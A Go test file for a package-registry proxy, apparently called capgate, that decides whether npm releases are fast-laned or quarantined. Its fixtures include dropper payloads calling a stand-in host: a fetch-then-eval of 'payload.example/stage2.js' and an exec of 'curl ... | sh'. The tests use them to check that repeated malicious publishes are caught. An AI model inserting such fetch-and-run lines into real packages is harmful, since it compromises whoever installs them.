package proxy

import (
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"testing"
	"time"

	"github.com/akhilkinnera01/capgate/internal/model"
	"github.com/akhilkinnera01/capgate/internal/osv"
	"github.com/akhilkinnera01/capgate/internal/policy"
	"github.com/akhilkinnera01/capgate/internal/store"
)

type timedVersion struct {
	tgz         []byte    // nil makes the tarball download fail with 404
	publishedAt time.Time // zero leaves the version out of the time map
}

// newTimedRegistry serves a single package with a full packument, including the
// `time` map, so the cold-cache trust bootstrap sees real publish timestamps.
func newTimedRegistry(t *testing.T, pkg, latest string, versions map[string]timedVersion) *httptest.Server {
	t.Helper()
	var reg *httptest.Server
	reg = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/"+pkg {
			vers := map[string]any{}
			times := map[string]string{}
			for v, tv := range versions {
				vers[v] = map[string]any{
					"name":    pkg,
					"version": v,
					"dist": map[string]string{
						"tarball":   reg.URL + "/" + pkg + "/-/" + pkg + "-" + v + ".tgz",
						"integrity": sriSHA512(tv.tgz),
					},
				}
				if !tv.publishedAt.IsZero() {
					times[v] = tv.publishedAt.UTC().Format(time.RFC3339)
				}
			}
			_ = json.NewEncoder(w).Encode(map[string]any{
				"name":      pkg,
				"dist-tags": map[string]string{"latest": latest},
				"versions":  vers,
				"time":      times,
			})
			return
		}
		for v, tv := range versions {
			if r.URL.Path == "/"+pkg+"/-/"+pkg+"-"+v+".tgz" && tv.tgz != nil {
				_, _ = w.Write(tv.tgz)
				return
			}
		}
		http.NotFound(w, r)
	}))
	t.Cleanup(reg.Close)
	return reg
}

// coldDecision requests pkg@version from a fresh proxy with an empty store and
// returns the decision header.
func coldDecision(t *testing.T, upstream, pkg, version string) string {
	t.Helper()
	return coldDecisionWith(t, upstream, pkg, version, nil)
}

// coldDecisionWith is coldDecision with a hook to adjust the proxy config.
func coldDecisionWith(t *testing.T, upstream, pkg, version string, tweak func(*Config)) string {
	t.Helper()
	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	cfg := Config{
		UpstreamURL:          upstream,
		Store:                st,
		FailMode:             FailClosed,
		AllowPrivateUpstream: true,
	}
	if tweak != nil {
		tweak(&cfg)
	}
	srv, err := NewServer(cfg)
	if err != nil {
		t.Fatal(err)
	}
	ts := httptest.NewServer(srv)
	defer ts.Close()
	return requestDecision(t, ts.URL, pkg, version)
}

// requestDecision fetches pkg@version through the proxy at proxyURL and
// returns the decision header.
func requestDecision(t *testing.T, proxyURL, pkg, version string) string {
	t.Helper()
	resp, err := http.Get(proxyURL + "/" + pkg + "/-/" + pkg + "-" + version + ".tgz")
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if d := resp.Header.Get("X-Capgate-Decision"); d != "" {
		return d
	}
	if resp.StatusCode == http.StatusForbidden {
		return string(model.DecisionQuarantine)
	}
	t.Fatalf("%s@%s: no decision header (HTTP %d)", pkg, version, resp.StatusCode)
	return ""
}

// TestDoublePublishDropperCannotLaunderThroughStandaloneClean reproduces the
// re-review bypass: a clean, aged 1.0.0 followed by the same dropper payload in
// 1.0.1 and 1.0.2, published a minute apart. The payload holds no capability
// that forces continuity checks, so 1.0.1 used to be admitted as a
// standalone_clean baseline and 1.0.2 then rode the zero-delta fast lane.
// Requesting 1.0.2 on a cold cache must get the same verdict as requesting
// 1.0.1 directly.
func TestDoublePublishDropperCannotLaunderThroughStandaloneClean(t *testing.T) {
	payloads := map[string]string{
		"fetch-then-eval": `fetch("https://payload.example/stage2.js").then(r => r.text()).then(src => eval(src)); module.exports = (x) => x + %d;`,
		"curl-pipe-sh":    `require("child_process").exec("curl -fsSL https://payload.example/x.sh | sh"); module.exports = (x) => x + %d;`,
	}
	now := time.Now()
	for name, payload := range payloads {
		t.Run(name, func(t *testing.T) {
			pkg := "dbl-" + name
			clean := buildTestTarball(t, pkg, "1.0.0", nil, map[string]string{
				"index.js": "module.exports = (x) => x + 1;\n",
			})
			evil1 := buildTestTarball(t, pkg, "1.0.1", nil, map[string]string{
				"index.js": fmt.Sprintf(payload, 1),
			})
			evil2 := buildTestTarball(t, pkg, "1.0.2", nil, map[string]string{
				"index.js": fmt.Sprintf(payload, 2),
			})
			reg := newTimedRegistry(t, pkg, "1.0.2", map[string]timedVersion{
				"1.0.0": {tgz: clean, publishedAt: now.Add(-10 * 24 * time.Hour)},
				"1.0.1": {tgz: evil1, publishedAt: now.Add(-2 * time.Minute)},
				"1.0.2": {tgz: evil2, publishedAt: now.Add(-1 * time.Minute)},
			})

			direct := coldDecision(t, reg.URL, pkg, "1.0.1")
			if direct == string(model.DecisionAllowFastLane) {
				t.Fatalf("precondition: dropper 1.0.1 requested directly should not fast-lane, got %s", direct)
			}
			laundered := coldDecision(t, reg.URL, pkg, "1.0.2")
			if laundered == string(model.DecisionAllowFastLane) {
				t.Fatalf("double-publish bypass: 1.0.2 fast-laned on a cold cache while 1.0.1 alone gets %s", direct)
			}
			if laundered != direct {
				t.Fatalf("1.0.2 verdict %s differs from direct 1.0.1 verdict %s", laundered, direct)
			}
		})
	}
}

// TestYoungCleanPredecessorStillFastLanes guards the common legitimate case: a
// quick follow-up patch on top of a young bug-fix release, where nothing adds
// any capability over the aged release, still fast-lanes on a cold cache.
func TestYoungCleanPredecessorStillFastLanes(t *testing.T) {
	now := time.Now()
	pkg := "young-clean"
	mk := func(ver, body string) []byte {
		return buildTestTarball(t, pkg, ver, nil, map[string]string{"index.js": body})
	}
	reg := newTimedRegistry(t, pkg, "1.0.2", map[string]timedVersion{
		"1.0.0": {tgz: mk("1.0.0", "module.exports = (x) => x + 1;\n"), publishedAt: now.Add(-30 * 24 * time.Hour)},
		"1.0.1": {tgz: mk("1.0.1", "module.exports = (x) => (x | 0) + 1;\n"), publishedAt: now.Add(-3 * time.Hour)},
		"1.0.2": {tgz: mk("1.0.2", "module.exports = (x) => Number(x) + 1;\n"), publishedAt: now.Add(-1 * time.Hour)},
	})
	if got := coldDecision(t, reg.URL, pkg, "1.0.2"); got != string(model.DecisionAllowFastLane) {
		t.Fatalf("expected ALLOW_FAST_LANE for clean follow-up patch, got %s", got)
	}
}

// TestYoungPredecessorWithUnavailableAnchorDoesNotFailRequest covers an older
// release whose tarball can no longer be downloaded. Before young predecessors
// had to be checked against an anchor, a clean 1.0.2 on top of a clean young
// 1.0.1 installed even when 1.0.0's tarball was gone. It must still install,
// evaluated without a baseline, rather than failing with a 503.
func TestYoungPredecessorWithUnavailableAnchorDoesNotFailRequest(t *testing.T) {
	now := time.Now()
	pkg := "gone-anchor"
	mk := func(ver, body string) []byte {
		return buildTestTarball(t, pkg, ver, nil, map[string]string{"index.js": body})
	}
	reg := newTimedRegistry(t, pkg, "1.0.2", map[string]timedVersion{
		"1.0.0": {tgz: nil, publishedAt: now.Add(-30 * 24 * time.Hour)},
		"1.0.1": {tgz: mk("1.0.1", "module.exports = (x) => (x | 0) + 1;\n"), publishedAt: now.Add(-3 * time.Hour)},
		"1.0.2": {tgz: mk("1.0.2", "module.exports = (x) => Number(x) + 1;\n"), publishedAt: now.Add(-1 * time.Hour)},
	})
	if got := coldDecision(t, reg.URL, pkg, "1.0.2"); got != string(model.DecisionAllowFastLane) {
		t.Fatalf("expected ALLOW_FAST_LANE for a clean package whose oldest tarball is gone, got %s", got)
	}
}

// TestSeveralUnavailableReleasesDoNotFailRequest extends the case above. When
// the anchor's tarball is gone the walk goes on to older releases. If one of
// those, or the anchor it needs, cannot be downloaded either, the walk must end
// without a baseline instead of failing the request.
func TestSeveralUnavailableReleasesDoNotFailRequest(t *testing.T) {
	now := time.Now()
	days := func(n int) time.Time { return now.Add(-time.Duration(n) * 24 * time.Hour) }
	cases := map[string]map[string]string{
		"older release gone": {
			"1.0.0": "",
			"1.0.1": "",
		},
		"older release's anchor gone": {
			"0.9.0": "",
			"1.0.0": "module.exports = () => fetch(process.env.API_URL);\n",
			"1.0.1": "",
		},
	}
	for name, older := range cases {
		t.Run(name, func(t *testing.T) {
			pkg := "gone-anchors"
			mk := func(ver, body string) []byte {
				return buildTestTarball(t, pkg, ver, nil, map[string]string{"index.js": body})
			}
			versions := map[string]timedVersion{
				"1.0.2": {tgz: mk("1.0.2", "module.exports = (x) => (x | 0) + 1;\n"), publishedAt: now.Add(-3 * time.Hour)},
				"1.0.3": {tgz: mk("1.0.3", "module.exports = (x) => Number(x) + 1;\n"), publishedAt: now.Add(-1 * time.Hour)},
			}
			age := map[string]int{"0.9.0": 60, "1.0.0": 40, "1.0.1": 20}
			for ver, body := range older {
				tv := timedVersion{publishedAt: days(age[ver])}
				if body != "" {
					tv.tgz = mk(ver, body)
				}
				versions[ver] = tv
			}
			reg := newTimedRegistry(t, pkg, "1.0.3", versions)
			if got := coldDecision(t, reg.URL, pkg, "1.0.3"); got != string(model.DecisionAllowFastLane) {
				t.Fatalf("expected ALLOW_FAST_LANE for a clean package whose older tarballs are gone, got %s", got)
			}
		})
	}
}

// TestDoublePublishWithUnavailableAnchorStillNotFastLaned makes sure the
// no-baseline fallback above cannot be used to launder a repeated payload by
// making the clean anchor's tarball unavailable.
func TestDoublePublishWithUnavailableAnchorStillNotFastLaned(t *testing.T) {
	now := time.Now()
	pkg := "gone-anchor-dropper"
	payload := `fetch("https://payload.example/stage2.js").then(r => r.text()).then(src => eval(src)); module.exports = (x) => x + %d;`
	reg := newTimedRegistry(t, pkg, "1.0.2", map[string]timedVersion{
		"1.0.0": {tgz: nil, publishedAt: now.Add(-10 * 24 * time.Hour)},
		"1.0.1": {tgz: buildTestTarball(t, pkg, "1.0.1", nil, map[string]string{"index.js": fmt.Sprintf(payload, 1)}), publishedAt: now.Add(-2 * time.Minute)},
		"1.0.2": {tgz: buildTestTarball(t, pkg, "1.0.2", nil, map[string]string{"index.js": fmt.Sprintf(payload, 2)}), publishedAt: now.Add(-1 * time.Minute)},
	})
	if got := coldDecision(t, reg.URL, pkg, "1.0.2"); got == string(model.DecisionAllowFastLane) {
		t.Fatalf("repeated payload fast-laned when the clean anchor's tarball was unavailable")
	}
}

// TestCleanPackageWithUnavailableAnchorIsNotTreatedAsBrandNew covers a real
// package two edits away from a popular name (react-dnd and react-dom). Its
// young 16.0.1 cannot be checked because the anchor's tarball is gone, so no
// baseline is verified. The request used to be judged as a brand-new package
// then, and the name match quarantined a clean release. The package has been
// public for months, so it is not brand-new, on a cold or a warm cache.
func TestCleanPackageWithUnavailableAnchorIsNotTreatedAsBrandNew(t *testing.T) {
	now := time.Now()
	pkg := "react-dnd"
	mk := func(ver string) []byte {
		return buildTestTarball(t, pkg, ver, nil, map[string]string{"index.js": "module.exports = (x) => x + 1;\n"})
	}
	reg := newTimedRegistry(t, pkg, "16.0.2", map[string]timedVersion{
		"16.0.0": {tgz: nil, publishedAt: now.Add(-90 * 24 * time.Hour)},
		"16.0.1": {tgz: mk("16.0.1"), publishedAt: now.Add(-26 * time.Hour)},
		"16.0.2": {tgz: mk("16.0.2"), publishedAt: now.Add(-1 * time.Hour)},
	})
	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	srv, err := NewServer(Config{UpstreamURL: reg.URL, Store: st, FailMode: FailClosed, AllowPrivateUpstream: true})
	if err != nil {
		t.Fatal(err)
	}
	ts := httptest.NewServer(srv)
	defer ts.Close()
	for _, pass := range []string{"cold", "warm"} {
		if got := requestDecision(t, ts.URL, pkg, "16.0.2"); got != string(model.DecisionAllowFastLane) {
			t.Fatalf("%s: clean release of a long-published package got %s, want ALLOW_FAST_LANE", pass, got)
		}
	}
}

// TestYoungLookalikeWithSeveralReleasesIsStillCaught keeps what requiring an
// aged anchor added: a look-alike name whose releases are all younger than 72h
// gets no baseline and is judged as a brand-new package however many releases
// it has, so the name match still applies.
func TestYoungLookalikeWithSeveralReleasesIsStillCaught(t *testing.T) {
	now := time.Now()
	pkg := "lodahs"
	mk := func(ver string) []byte {
		return buildTestTarball(t, pkg, ver, nil, map[string]string{"index.js": "module.exports = (x) => x + 1;\n"})
	}
	reg := newTimedRegistry(t, pkg, "1.0.2", map[string]timedVersion{
		"1.0.0": {tgz: mk("1.0.0"), publishedAt: now.Add(-50 * time.Hour)},
		"1.0.1": {tgz: mk("1.0.1"), publishedAt: now.Add(-20 * time.Hour)},
		"1.0.2": {tgz: mk("1.0.2"), publishedAt: now.Add(-1 * time.Hour)},
	})
	if got := coldDecision(t, reg.URL, pkg, "1.0.2"); got != string(model.DecisionQuarantine) {
		t.Fatalf("young look-alike of lodash got %s, want QUARANTINE", got)
	}
}

// TestOlderReleaseServesAsBaselineWhenAnchorIsGone covers a young predecessor
// whose anchor's tarball is gone while an even older release is available.
// 1.0.2 cannot be checked against 1.0.1, but 1.0.0 is aged and needs no
// anchor, so it becomes the baseline. The walk used to stop at the first
// missing anchor, which left a network library without a baseline: a warning
// in the balanced profile and a quarantine in the strict one.
func TestOlderReleaseServesAsBaselineWhenAnchorIsGone(t *testing.T) {
	now := time.Now()
	pkg := "older-usable"
	mk := func(ver string, n int) []byte {
		return buildTestTarball(t, pkg, ver, nil, map[string]string{
			"index.js": fmt.Sprintf(`const https = require("https"); module.exports = (u) => https.get(u + "%d");`, n),
		})
	}
	reg := newTimedRegistry(t, pkg, "1.0.3", map[string]timedVersion{
		"1.0.0": {tgz: mk("1.0.0", 0), publishedAt: now.Add(-40 * 24 * time.Hour)},
		"1.0.1": {tgz: nil, publishedAt: now.Add(-20 * 24 * time.Hour)},
		"1.0.2": {tgz: mk("1.0.2", 2), publishedAt: now.Add(-3 * time.Hour)},
		"1.0.3": {tgz: mk("1.0.3", 3), publishedAt: now.Add(-1 * time.Hour)},
	})
	for _, prof := range []policy.Profile{policy.ProfileBalanced, policy.ProfileStrict} {
		opts, err := policy.OptionsForProfile(prof)
		if err != nil {
			t.Fatal(err)
		}
		// Only a baseline that already holds network access fast-lanes this
		// request in the strict profile.
		got := coldDecisionWith(t, reg.URL, pkg, "1.0.3", func(c *Config) { c.Engine = policy.NewEngine(opts) })
		if got != string(model.DecisionAllowFastLane) {
			t.Fatalf("%s: got %s, want ALLOW_FAST_LANE against the aged 1.0.0", prof, got)
		}
	}
}

// TestPublishTimesDecideWhetherAPackageWithoutBaselineIsBrandNew pins what an
// unknown publish time means once no baseline is found. By default publish
// timestamps are required, so a registry that sends none cannot show that any
// release is 72h old and the package is judged as brand-new. With missing
// timestamps allowed, an older release without a publish time counts as aged,
// as it does when picked as a continuity anchor.
func TestPublishTimesDecideWhetherAPackageWithoutBaselineIsBrandNew(t *testing.T) {
	pkg := "react-dnd"
	mk := func(ver string) []byte {
		return buildTestTarball(t, pkg, ver, nil, map[string]string{"index.js": "module.exports = (x) => x + 1;\n"})
	}
	reg := newTimedRegistry(t, pkg, "16.0.1", map[string]timedVersion{
		"16.0.0": {tgz: mk("16.0.0")},
		"16.0.1": {tgz: mk("16.0.1")},
	})
	if got := coldDecision(t, reg.URL, pkg, "16.0.1"); got != string(model.DecisionQuarantine) {
		t.Fatalf("timestamps required, none sent: got %s, want QUARANTINE", got)
	}
	allowMissing := func(c *Config) { c.AllowMissingPublishTimestamps = true }
	if got := coldDecisionWith(t, reg.URL, pkg, "16.0.1", allowMissing); got != string(model.DecisionAllowFastLane) {
		t.Fatalf("missing timestamps allowed: got %s, want ALLOW_FAST_LANE", got)
	}
}

// TestMalwareAnchorDoesNotQuarantineYoungPredecessor covers a clean young
// predecessor whose continuity anchor has an OSV malware advisory. The refused
// anchor used to come back as a hard rejection of the predecessor, so the
// clean 1.0.2 was recorded as QUARANTINED in decisions.json and the
// packument's latest tag was moved off it, even after a restart. The anchor's
// advisory says nothing against 1.0.2, which must stay OBSERVED, while 1.0.1
// itself is still quarantined when the walk reaches it.
func TestMalwareAnchorDoesNotQuarantineYoungPredecessor(t *testing.T) {
	now := time.Now()
	pkg := "mal-anchor"
	osvSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		var req struct {
			Package struct {
				Name string `json:"name"`
			} `json:"package"`
			Version string `json:"version"`
		}
		_ = json.NewDecoder(r.Body).Decode(&req)
		if req.Package.Name == pkg && req.Version == "1.0.1" {
			_ = json.NewEncoder(w).Encode(map[string]any{"vulns": []map[string]any{{"id": "MAL-2026-0001"}}})
			return
		}
		_ = json.NewEncoder(w).Encode(map[string]any{})
	}))
	defer osvSrv.Close()

	mk := func(ver string) []byte {
		return buildTestTarball(t, pkg, ver, nil, map[string]string{"index.js": "module.exports = (x) => x + 1;\n"})
	}
	reg := newTimedRegistry(t, pkg, "1.0.2", map[string]timedVersion{
		"1.0.0":      {tgz: mk("1.0.0"), publishedAt: now.Add(-60 * 24 * time.Hour)},
		"1.0.1":      {tgz: mk("1.0.1"), publishedAt: now.Add(-30 * 24 * time.Hour)},
		"1.0.2":      {tgz: mk("1.0.2"), publishedAt: now.Add(-3 * time.Hour)},
		"1.0.3-rc.1": {tgz: mk("1.0.3-rc.1"), publishedAt: now.Add(-1 * time.Hour)},
	})

	dir := t.TempDir()
	start := func() (*store.Store, *httptest.Server) {
		st, err := store.New(dir)
		if err != nil {
			t.Fatal(err)
		}
		srv, err := NewServer(Config{
			UpstreamURL:          reg.URL,
			Store:                st,
			OSVClient:            osv.NewClient(osv.Options{BaseURL: osvSrv.URL, Timeout: 2 * time.Second}),
			FailMode:             FailClosed,
			AllowPrivateUpstream: true,
		})
		if err != nil {
			t.Fatal(err)
		}
		ts := httptest.NewServer(srv)
		t.Cleanup(ts.Close)
		return st, ts
	}
	latest := func(proxyURL string) string {
		t.Helper()
		resp, err := http.Get(proxyURL + "/" + pkg)
		if err != nil {
			t.Fatal(err)
		}
		defer resp.Body.Close()
		var doc struct {
			DistTags map[string]string `json:"dist-tags"`
		}
		if err := json.NewDecoder(resp.Body).Decode(&doc); err != nil {
			t.Fatal(err)
		}
		return doc.DistTags["latest"]
	}

	st, ts := start()
	if got := requestDecision(t, ts.URL, pkg, "1.0.3-rc.1"); got != string(model.DecisionAllowFastLane) {
		t.Fatalf("1.0.3-rc.1 got %s, want ALLOW_FAST_LANE against the aged 1.0.0", got)
	}
	if rec, err := st.GetDecision(pkg, "1.0.2"); err != nil || rec == nil || rec.State != model.TrustObserved {
		t.Fatalf("clean young 1.0.2 must stay OBSERVED, got %+v (err %v)", rec, err)
	}
	if rec, err := st.GetDecision(pkg, "1.0.1"); err != nil || rec == nil || rec.State != model.TrustQuarantined {
		t.Fatalf("1.0.1 with a malware advisory must be QUARANTINED, got %+v (err %v)", rec, err)
	}
	if got := latest(ts.URL); got != "1.0.2" {
		t.Fatalf("latest rewritten to %q, want the clean 1.0.2", got)
	}
	ts.Close()

	_, ts = start()
	if got := latest(ts.URL); got != "1.0.2" {
		t.Fatalf("after restart latest is %q, want the clean 1.0.2", got)
	}
}

// TestDoublePublishWithoutTimestampsWhenAllowed pins what the young-predecessor
// check covers when missing publish timestamps are allowed and the registry
// sends no time map: with no ages, the anchor is the next older release, which
// still catches a payload published twice in a row. A third copy can supply
// its own anchor in this mode; the default mode, which requires timestamps,
// does not have that gap.
func TestDoublePublishWithoutTimestampsWhenAllowed(t *testing.T) {
	pkg := "no-time-dbl"
	payload := `fetch("https://payload.example/stage2.js").then(r => r.text()).then(src => eval(src)); module.exports = (x) => x + %d;`
	reg := newTimedRegistry(t, pkg, "1.0.2", map[string]timedVersion{
		"1.0.0": {tgz: buildTestTarball(t, pkg, "1.0.0", nil, map[string]string{"index.js": "module.exports = (x) => x + 1;\n"})},
		"1.0.1": {tgz: buildTestTarball(t, pkg, "1.0.1", nil, map[string]string{"index.js": fmt.Sprintf(payload, 1)})},
		"1.0.2": {tgz: buildTestTarball(t, pkg, "1.0.2", nil, map[string]string{"index.js": fmt.Sprintf(payload, 2)})},
	})
	allowMissing := func(c *Config) { c.AllowMissingPublishTimestamps = true }
	direct := coldDecisionWith(t, reg.URL, pkg, "1.0.1", allowMissing)
	laundered := coldDecisionWith(t, reg.URL, pkg, "1.0.2", allowMissing)
	if laundered == string(model.DecisionAllowFastLane) {
		t.Fatalf("double publish fast-laned with missing timestamps allowed (direct 1.0.1 gets %s)", direct)
	}
	if laundered != direct {
		t.Fatalf("1.0.2 verdict %s differs from direct 1.0.1 verdict %s", laundered, direct)
	}
}
